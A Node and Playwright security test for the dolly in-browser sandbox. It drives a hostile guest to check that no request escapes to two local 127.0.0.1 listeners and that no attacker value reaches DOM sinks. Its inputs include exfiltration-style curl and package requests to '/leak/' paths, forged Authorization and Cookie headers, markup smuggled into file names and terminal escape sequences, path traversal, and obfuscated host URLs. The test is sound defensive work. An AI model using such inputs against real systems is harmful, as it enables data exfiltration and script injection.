// The perimeter's request and sink ledger (arch-03 plan, step 0). A hostile guest drives the
// modules its session has with a marker and the URLs of two listeners on 127.0.0.1 (one answers
// 404 without CORS, one answers with CORS). Recorded: every request of the browser context and
// every response, in Chromium also every request DevTools sees, what arrives at the listeners, every value written to a sink that loads or
// runs code, markup or a URL, and every element added that loads or navigates. Without http@0
// nothing may reach a listener; with it only the requests of the callers that ask the policy;
// every other request of the page is a file its own server serves, and no sink value carries the
// marker or a listener's origin. Configurations: (b) the site's route for `system` with every
// module, no policy; (c) the site's route for `default` with the policy { rules: [] }; (a) the same without a policy; (d) a page of one's own that calls boot()
// as docs/embedding.md writes it, with default's modules but nena@0 and no `http` option; (e) the
// same with a rule admitting the CORS listener.
// FAILS UNTIL STEP 1 of the plan (H1, tasks/20261201-143005-packages-network): packages@0
// fetches a directory the guest names without http@0, so in (a), (d) and (e) `amy server`
// reaches the listeners.
// Usage: node test/perimeter-browser.mjs [chromium|firefox ...]
import assert from "node:assert/strict";
import { createServer } from "node:http";
import { browserTest, workbench } from "./browser.mjs";
import { siteReference } from "../page/static-asset.mjs";
import catalog from "../dist/dolly-images.json" with { type: "json" };
import { hostManifests } from "../host/manifests.mjs";

const marker = "PERIMETER-MARKER";

// Each request that arrives: its method and path, and the credentials the page could add.
async function listener(answer) {
  const arrived = [];
  const server = createServer((request, response) => {
    arrived.push({ line: `${request.method} ${request.url}`, cookie: request.headers.cookie, referer: request.headers.referer });
    answer(request, response);
  });
  await new Promise(resolve => server.listen(0, "127.0.0.1", resolve));
  return { arrived, origin: `http://127.0.0.1:${server.address().port}`,
    close: () => new Promise(resolve => { server.close(resolve); server.closeAllConnections(); }) };
}
const silent = await listener((request, response) => response.writeHead(404).end());
const answering = await listener((request, response) => request.url === "/curl/redirect"
  ? response.writeHead(302, { location: `${silent.origin}/curl/redirected`, "access-control-allow-origin": "*" }).end()
  : response.writeHead(200, { "access-control-allow-origin": "*", "content-type": "text/plain" })
    .end(`${marker} <a href="${silent.origin}/inbound">x</a>\n`));
const listeners = [silent, answering];

// Runs before any script of the page: each write to a sink is kept as [sink, value].
function recordSinks() {
  const ledger = globalThis.__perimeter = { sinks: [], elements: [] };
  const record = (sink, value) => ledger.sinks.push([sink, String(value)]);
  for (const [type, property] of [[Element, "innerHTML"], [Element, "outerHTML"], [HTMLIFrameElement, "srcdoc"],
    [HTMLIFrameElement, "src"], [HTMLAnchorElement, "href"], [HTMLScriptElement, "src"], [HTMLImageElement, "src"],
    [HTMLLinkElement, "href"], [HTMLFormElement, "action"]]) {
    const descriptor = Object.getOwnPropertyDescriptor(type.prototype, property);
    Object.defineProperty(type.prototype, property, { ...descriptor, set(value) {
      record(`${type.name}.${property}`, value);
      return descriptor.set.call(this, value);
    } });
  }
  const methods = [[Element.prototype, "insertAdjacentHTML", ([, text]) => text], [Document.prototype, "write", values => values.join("")],
    [Document.prototype, "writeln", values => values.join("")], [window, "open", ([url]) => url],
    [URL, "createObjectURL", ([object]) => `blob of type ${object?.type}`],
    [Element.prototype, "setAttribute", ([name, value]) => /^(?:href|src|srcdoc|style|action|formaction|on.*)$/i.test(name) ? `${name}=${value}` : null]];
  for (const [owner, name, value] of methods) {
    owner[name] = new Proxy(owner[name], { apply(target, self, values) {
      const recorded = value(values);
      if (recorded !== null) record(name, recorded);
      return Reflect.apply(target, self, values);
    } });
  }
  // The harness calls eval itself (Playwright's waitForFunction): kept are the calls with a page file on the stack.
  const fromPage = () => new Error().stack.includes(`${location.origin}/`);
  for (const name of ["eval", "Function", "Worker", "SharedWorker"].filter(name => globalThis[name])) {
    globalThis[name] = new Proxy(globalThis[name], {
      apply(target, self, values) { if (fromPage()) record(name, values.join(",")); return Reflect.apply(target, self, values); },
      construct(target, values, newTarget) { if (fromPage()) record(name, values[0]); return Reflect.construct(target, values, newTarget); },
    });
  }
  new MutationObserver(records => {
    for (const node of records.flatMap(record => [...record.addedNodes])) {
      if (node.nodeType !== Node.ELEMENT_NODE) continue;
      for (const element of [node, ...node.querySelectorAll("*")]) {
        if (["a", "area", "iframe", "frame", "script", "link", "img", "form", "object", "embed", "base", "meta"].includes(element.localName)) {
          ledger.elements.push(`${element.localName} ${element.getAttribute("href") ?? element.getAttribute("src") ?? element.getAttribute("action") ?? ""}`);
        }
      }
    }
  }).observe(document, { childList: true, subtree: true });
}

// The page of one's own that docs/embedding.md writes, its script a file (no inline script), at
// /perimeter-embed?policy=JSON for an `http` option with that policy.
const embedding = `<!doctype html><meta charset="utf-8"><link rel="icon" href="data:,">
<main id="dolly" style="position:fixed;inset:0"></main><script type="module" src="/perimeter-embed.mjs"></script>`;
const embeddingScript = `import { boot } from "/page/browser.mjs";
const modules = ["runtime", "display", "download", "input", "packages", "snapshot", "upload"]
  .map(name => new URL("/host/" + name + "/module.json", location.href).href);
const policy = new URL(location.href).searchParams.get("policy");
globalThis.embedded = await boot(document.querySelector("#dolly"), { images: new URL("/", location.href).href, image: "default",
  modules, ...policy ? { http: { policy: JSON.parse(policy) } } : {} });`;
async function handle(request, response, path, headers) {
  const [type, body] = { "/perimeter-embed": ["text/html", embedding], "/perimeter-embed.mjs": ["text/javascript", embeddingScript] }[path] ?? [];
  if (body) response.writeHead(200, { ...headers, "content-type": type }).end(body);
  return body !== undefined;
}

// Chromium's own record of every request ("METHOD URL"), nested Workers included: a DevTools
// connection of the test's that attaches to every target and, recursively, to its children.
const devtoolsPort = await new Promise(resolve => {
  const probe = createServer().listen(0, "127.0.0.1", () => { const { port } = probe.address(); probe.close(() => resolve(port)); });
});
let devtools = null;
const launch = { chromium: [`--remote-debugging-port=${devtoolsPort}`] };
async function devtoolsRecorder() {
  const { webSocketDebuggerUrl } = await (await fetch(`http://127.0.0.1:${devtoolsPort}/json/version`)).json();
  const socket = new WebSocket(webSocketDebuggerUrl), requests = [];
  let id = 0;
  const send = (method, params, sessionId) => socket.send(JSON.stringify({ id: ++id, method, params, sessionId }));
  const attach = sessionId => send("Target.setAutoAttach", { autoAttach: true, waitForDebuggerOnStart: false, flatten: true }, sessionId);
  socket.addEventListener("message", ({ data }) => {
    const { method, params } = JSON.parse(data);
    if (method === "Target.attachedToTarget") { send("Network.enable", {}, params.sessionId); attach(params.sessionId); }
    if (method === "Network.requestWillBeSent") requests.push(`${params.request.method} ${params.request.url}`);
  });
  await new Promise(resolve => socket.addEventListener("open", resolve, { once: true }));
  attach();
  return { requests };
}

// Records PAGE's requests, responses and sink writes from before its first script.
async function record(page) {
  const requests = [], statuses = new Map();
  page.context().on("request", request => requests.push(`${request.method()} ${request.url()}`));
  page.context().on("response", response => statuses.set(response.url(), response.status()));
  await page.addInitScript(recordSinks);
  return { requests, statuses };
}

// Runs the hostile guest in PAGE, booted, whose session is the global API, and checks the ledger.
// With http@0 the guest's requests may reach the listeners under the paths ALLOWED, through the
// callers that ask the policy (amy's /leak/, curl's /curl/, a build's /source/), never with the page's cookie or a
// referer; DIRECTORIES are amy's, EXTRA(submit, page) further commands.
async function hostileGuest(label, page, api, origin, { requests, statuses }, { http = false, allowed = [],
  directories = [`${silent.origin}/leak/${marker}/`, `${answering.origin}/leak/${marker}/`, `${origin}/leak/${marker}/`], extra } = {}) {
  const submit = command => page.evaluate(([api, command]) => globalThis[api].submit(command), [api, command]);
  assert.equal(await page.evaluate(api => globalThis[api].hostModules.includes("http@0"), api), http, label);
  const title = await page.title();
  for (const listener of listeners) listener.arrived.length = 0;
  devtools?.requests.splice(0);
  // packages@0: another directory, the path the guest's.
  for (const directory of directories) await submit(`amy server ${directory}; amy list; amy install ${marker}`);
  await extra?.(submit, page);
  // The terminal: an OSC 8 hyperlink, OSC 0 and 2 titles, an OSC 52 clipboard write, OSC 7, markup as text.
  await submit(`printf '\\033]8;;${silent.origin}/osc8\\033\\\\link\\033]8;;\\033\\\\\\n'`);
  await submit(`printf '\\033]0;${marker}<img src=x>\\007\\033]2;${silent.origin}/title\\007\\n'`);
  await submit(`printf '\\033]52;c;${Buffer.from(marker).toString("base64")}\\007\\033]7;file://${silent.origin.slice(7)}/osc7\\007\\n'`);
  await submit(`printf '%s\\n' '<a href="${silent.origin}/a">${marker}</a><script src="${silent.origin}/s"></script><img src="${silent.origin}/i">'`);
  // download@0: a name with markup.
  await submit(`echo x > '/tmp/<img src=x>${marker}.txt'; download '/tmp/<img src=x>${marker}.txt'`);
  // nena@0: names that are no module.
  await submit(`nena enable '${marker}<img src=x>'; nena enable ${silent.origin}/nena; nena disable '../${marker}'`);
  await page.waitForTimeout(1000);
  const ledger = await page.evaluate(() => globalThis.__perimeter);

  // The listeners are the ground truth; the context's record, and in Chromium its DevTools
  // record, must agree with them, by URL: a browser records a request it preflights, the
  // listener its OPTIONS.
  const atListeners = listeners.flatMap(listener => listener.arrived.map(({ line }) => `${listener.origin} ${line}`)).sort();
  const urls = lines => [...new Set(lines.map(line => line.replace(/ [A-Z]+ /, "")))].sort();
  const toListeners = lines => lines.flatMap(request => {
    const [method, url] = request.split(" "), target = new URL(url);
    return listeners.some(listener => listener.origin === target.origin) ? [`${target.origin} ${method} ${target.pathname}${target.search}`] : [];
  });
  assert.deepEqual(urls(toListeners(requests)), urls(atListeners), `${label}: the browser's record and the listeners' disagree`);
  if (devtools) assert.deepEqual(urls(toListeners(devtools.requests)), urls(atListeners), `${label}: DevTools' record and the listeners' disagree`);
  const admitted = path => allowed.some(prefix => path.startsWith(prefix));
  assert.deepEqual(atListeners.filter(line => !admitted(line.split(" ")[2])), [], `${label}: a request reached a listener`);
  assert.deepEqual(listeners.flatMap(listener => listener.arrived).filter(({ cookie, referer }) => cookie || referer), [],
    `${label}: a request carried the page's cookie or a referer`);
  // Every other request is a file the page's own server serves, its path not the guest's.
  const foreign = [...requests, ...devtools?.requests ?? []].filter(request => {
    const url = request.split(" ")[1];
    if (/^(?:blob|data):/.test(url)) return false;
    const target = new URL(url);
    if (listeners.some(listener => listener.origin === target.origin)) return !admitted(target.pathname);
    return target.origin !== origin || url.includes(marker) || statuses.get(url) === 404;
  });
  assert.deepEqual(foreign, [], `${label}: a request beyond the page's own files`);
  // No sink value carries the guest's marker or a listener; every URL a sink takes is the page's.
  const guestValue = value => value.includes(marker) || value.includes("<img src=x") ||
    listeners.some(listener => value.includes(listener.origin) || value.includes(listener.origin.slice(7)));
  assert.deepEqual(ledger.sinks.filter(([, value]) => guestValue(value)), [], `${label}: a sink took a guest value`);
  assert.deepEqual(ledger.sinks.filter(([sink]) => ["eval", "Function", "SharedWorker", "open", "write", "writeln"].includes(sink)), [], label);
  const pageUrl = value => /^(?:blob|data):|^about:blank$/.test(value) || new URL(value, origin).origin === origin;
  const urlSinks = ["HTMLIFrameElement.src", "HTMLAnchorElement.href", "HTMLScriptElement.src", "HTMLImageElement.src",
    "HTMLLinkElement.href", "HTMLFormElement.action", "Worker"];
  assert.deepEqual(ledger.sinks.filter(([sink, value]) => urlSinks.includes(sink) && !pageUrl(value)), [], label);
  assert.deepEqual(ledger.elements.filter(element => guestValue(element) || !pageUrl(element.split(" ")[1] || "about:blank")), [], label);
  assert.equal(await page.title(), title, label);
  await page.close();
}

// (b): the site's route for `system` with every module the repository builds (http@0 among them),
// no policy (the site's admits every URL), the page's cookie set for its host: the guest's own
// requests arrive, as curl's, amy's and a build's SOURCE row's alone and without the cookie;
// html@0 shows a document whose every URL is a listener's and closes; recipes whose FROM or
// INSTALL name a listener are refused before anything is fetched.
const hostileDocument = `<p>report</p><img src="${silent.origin}/html/img"><a href="${silent.origin}/html/a">a</a>
<link rel="stylesheet" href="${silent.origin}/html/css"><iframe src="${silent.origin}/html/iframe"></iframe>
<form action="${silent.origin}/html/form"><button>Send</button></form><div style="background:url(${silent.origin}/html/style)">x</div>`;
const system = catalog.images.find(({ image }) => image === "system");
const pin = `${siteReference(system.dollyfile)} ${system.sha256}`, zero = "0".repeat(64), host = silent.origin.slice(7);
const head = `DOLLY 8\nAPPLICATION perimeter\n${system.hostRequirements.map(module => `REQUIRES HOST ${module}\n`).join("")}`;
const recipes = {
  "source.dolly": `${head}FROM ${pin}\nSOURCE ${silent.origin}/source/x ${zero} /x\n` +
    `SOURCE /\\${host}/source-site/x ${zero} /y\nENTRY /bin/slop\n`,
  ...Object.fromEntries([`FROM ///${host}/from/x ${zero}`, `FROM /\\${host}/from/x ${zero}`, `FROM ${silent.origin}/from/x ${zero}`,
    `FROM ${pin}\nINSTALL ///${host}/install/x ${zero}`, `FROM ${pin}\nINSTALL /\\${host}/install/x ${zero}`]
    .map((rows, index) => [`refused-${index}.dolly`, `${head}${rows}\nENTRY /bin/slop\n`])),
};
await browserTest("perimeter, http@0", { image: "system", timeout: 600_000, launch }, async ({ name, server, open }) => {
  devtools = name === "chromium" ? await devtoolsRecorder() : null;
  const origin = server.origin;
  let recorded;
  const files = Object.fromEntries([["/home/dolly/hostile.html", hostileDocument],
    ...Object.entries(recipes).map(([name, text]) => [`/home/dolly/${name}`, text])]);
  const image = await workbench(hostManifests.map(({ name }) => name), ["html", "amy"], { files });
  const { page } = await open({ ...image, async setup(page) {
    await page.context().addCookies([{ name: "page", value: "page-cookie", url: origin }]);
    recorded = await record(page);
    await image.setup(page);
  } });
  assert.deepEqual((await page.evaluate(() => __dolly.hostModules)).toSorted(),
    hostManifests.map(({ name, version }) => `${name}@${version}`).toSorted());
  await hostileGuest("(b) the site, system with every module", page, "__dolly", origin, recorded, {
    http: true, allowed: ["/leak/", "/curl/", "/source/"],
    directories: [`${silent.origin}/leak/${marker}/`, `${answering.origin}/leak/${marker}/`],
    async extra(submit, page) {
      for (const target of [`${silent.origin}/curl/silent`, `${answering.origin}/curl/answering`, `${answering.origin}/curl/redirect`]) {
        await submit(`curl -sSL ${target} > /dev/null`);
      }
      // A header the browser preflights (the listeners refuse it) and one it never sends.
      await submit(`curl -sS -H 'Authorization: Bearer ${marker}' ${answering.origin}/curl/authorization > /dev/null`);
      await submit(`curl -sS -H 'Cookie: guest=${marker}' ${answering.origin}/curl/cookie > /dev/null`);
      assert.ok(silent.arrived.some(({ line }) => line === "GET /curl/silent"), "curl's request through http@0");
      const shown = submit("html /home/dolly/hostile.html");
      shown.catch(() => {}); // A failing test closes the page under it.
      await page.frameLocator("#html-popup iframe").locator("body").waitFor();
      await page.locator("#html-popup").getByRole("button", { name: "Close" }).click();
      await shown;
      // build@0: each recipe POSTed as a guest's request; a refused one is answered 400.
      for (const name of Object.keys(recipes)) {
        await submit(`curl -sS --data-binary @/home/dolly/${name} https://build.dolly.invalid/v1/builds > /tmp/${name}.log`);
      }
      assert.ok(silent.arrived.some(({ line }) => line === "GET /source/x"), "the build's SOURCE row through the policy");
    },
  });
});

await browserTest("perimeter", { image: "default", timeout: 600_000, server: { handle }, launch }, async ({ name, browser, server, open }) => {
  devtools = name === "chromium" ? await devtoolsRecorder() : null;
  const origin = server.origin;
  for (const [label, policy] of [["(c) the site, { rules: [] }", { rules: [] }], ["(a) the site, no policy", undefined]]) {
    let recorded;
    const { page } = await open({ policy, async setup(page) { recorded = await record(page); } });
    await hostileGuest(label, page, "__dolly", origin, recorded);
  }
  for (const [label, policy] of [["(d) an embedding, no http option", undefined],
    ["(e) an embedding, a rule for the CORS listener", { rules: [{ origin: answering.origin, pathPrefix: "/", methods: ["GET"] }] }]]) {
    const page = await browser.newPage();
    page.setDefaultTimeout(30000);
    const recorded = await record(page);
    await page.goto(`${origin}/perimeter-embed${policy ? `?policy=${encodeURIComponent(JSON.stringify(policy))}` : ""}`);
    await page.waitForFunction(() => globalThis.embedded);
    await page.evaluate(() => embedded.waitForInteractiveTerminal(/dolly:[^\n]*\$\s*$/, "the shell"));
    await hostileGuest(label, page, "embedded", origin, recorded);
  }
});
for (const listener of listeners) await listener.close();
